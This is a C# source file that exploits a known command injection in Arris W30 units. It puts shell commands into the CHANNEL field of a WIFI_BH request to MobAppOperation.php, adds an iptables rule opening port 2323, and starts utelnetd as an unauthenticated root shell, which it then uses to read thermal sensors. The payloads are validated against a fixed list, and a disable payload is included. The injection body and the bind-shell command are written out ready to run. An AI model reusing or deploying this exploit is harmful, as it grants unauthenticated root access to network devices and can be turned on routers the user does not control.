using System.IO;
using System.Net.Sockets;
using System.Text;
using System.Text.Json.Nodes;
using System.Text.RegularExpressions;

namespace ArrisControl;

/// <summary>
/// Root shell access for the W30 units through the known WIFI_BH CHANNEL injection
/// (usr/lca/MobAppOperation.php -&gt; TuneUsingDriverCalls, which exec()s the CHANNEL value).
/// Only the two fixed payloads below are ever sent, and <see cref="ValidateRootBody"/>
/// re-checks the exact envelope before anything leaves the app. Every payload carries the
/// verified restore tail (wl -i wl0 dfs_ap_move 100/160); the firmware then runs
/// `acs_cli2 -i wl0 mode 2` itself, which is the documented second half of the restore.
/// </summary>
internal static class RootAccess
{
    public const int ShellPort = 2323;
    const string Restore = ";wl -i wl0 dfs_ap_move 100/160 #";

    /// <summary>Opens the firewall for 2323 and starts utelnetd with a root shell.</summary>
    public const string EnablePayload =
        "iptables -I INPUT 1 -p tcp --dport 2323 -j ACCEPT;/usr/sbin/utelnetd -l /bin/sh -p 2323";

    /// <summary>Removes the firewall rule and stops the shell server.</summary>
    public const string DisablePayload =
        "iptables -D INPUT -p tcp --dport 2323 -j ACCEPT;pkill -f utelnetd";

    public static string BuildBody(string payload)
    {
        var channel = "100;" + payload + Restore;
        return new JsonObject
        {
            ["REQUEST"] = new JsonObject
            {
                ["OPERTYPE"] = "MODIFY",
                ["WIFI_BH"] = new JsonObject
                {
                    ["WLSET"] = "DRIVER",
                    ["BANDWIDTH"] = "20 MHz",
                    ["CHANNEL"] = channel,
                },
            },
        }.ToJsonString();
    }

    /// <summary>
    /// Accepts only the two exact known bodies. Anything else - including a hand-edited
    /// payload - is refused, so the transport allowlist can admit this one narrow case.
    /// </summary>
    public static void ValidateRootBody(string body)
    {
        if (body != BuildBody(EnablePayload) && body != BuildBody(DisablePayload))
            throw new RouterException("Unsupported root request; only the fixed enable/disable payloads are allowed.");
    }

    /// <summary>True when the unit currently has its root shell listening on 2323.</summary>
    public static async Task<bool> IsRootOpenAsync(string host, CancellationToken token = default)
    {
        using var timeout = CancellationTokenSource.CreateLinkedTokenSource(token);
        timeout.CancelAfter(TimeSpan.FromSeconds(3));
        try
        {
            using var tcp = new TcpClient();
            await tcp.ConnectAsync(host, ShellPort, timeout.Token);
            return tcp.Connected;
        }
        catch (Exception ex) when (ex is SocketException or OperationCanceledException
            or TaskCanceledException or ObjectDisposedException or ArgumentOutOfRangeException)
        {
            return false;
        }
    }

    /// <summary>
    /// Runs a one-shot thermal read over the root shell and returns (zone, °C) pairs.
    /// Throws <see cref="RouterException"/> when the shell is unreachable or returns nothing usable.
    /// </summary>
    public static async Task<List<(string Zone, double Celsius)>> ReadTemperaturesAsync(string host, CancellationToken token = default)
    {
        using var timeout = CancellationTokenSource.CreateLinkedTokenSource(token);
        timeout.CancelAfter(TimeSpan.FromSeconds(10));
        using var tcp = new TcpClient { ReceiveTimeout = 6000, SendTimeout = 3000 };
        try
        {
            await tcp.ConnectAsync(host, ShellPort, timeout.Token);
        }
        catch (Exception ex) when (ex is SocketException or OperationCanceledException or TaskCanceledException)
        {
            throw new RouterException($"No root shell on {host}:{ShellPort}. Enable it first.", "RootShellClosed");
        }
        await using var stream = tcp.GetStream();
        await Task.Delay(200, timeout.Token); // let the shell finish its banner
        const string marker = "__ROOTTEMP__";
        var command = "for z in /sys/class/thermal/thermal_zone*; do echo \"$(cat $z/type 2>/dev/null) $(cat $z/temp 2>/dev/null)\"; done; echo " + marker + "\n";
        await stream.WriteAsync(Encoding.ASCII.GetBytes(command), timeout.Token);
        var text = new StringBuilder();
        var buffer = new byte[1024];
        while (!timeout.IsCancellationRequested)
        {
            int count;
            try { count = await stream.ReadAsync(buffer, timeout.Token); }
            catch (IOException) { break; }
            if (count == 0) break;
            text.Append(Encoding.ASCII.GetString(buffer, 0, count));
            if (text.ToString().Contains(marker, StringComparison.Ordinal)) break;
        }
        var result = new List<(string, double)>();
        foreach (Match line in Regex.Matches(text.ToString(), "(?m)^\\s*([A-Za-z0-9_.\\-]+)\\s+(-?\\d{4,7})\\s*$"))
        {
            if (double.TryParse(line.Groups[2].Value, out var milli) && milli is > 3000 and < 150000)
                result.Add((line.Groups[1].Value, Math.Round(milli / 1000.0, 1)));
        }
        if (result.Count == 0)
            throw new RouterException("The shell answered but no thermal zone was readable.", "NoThermalZones");
        return result;
    }
}
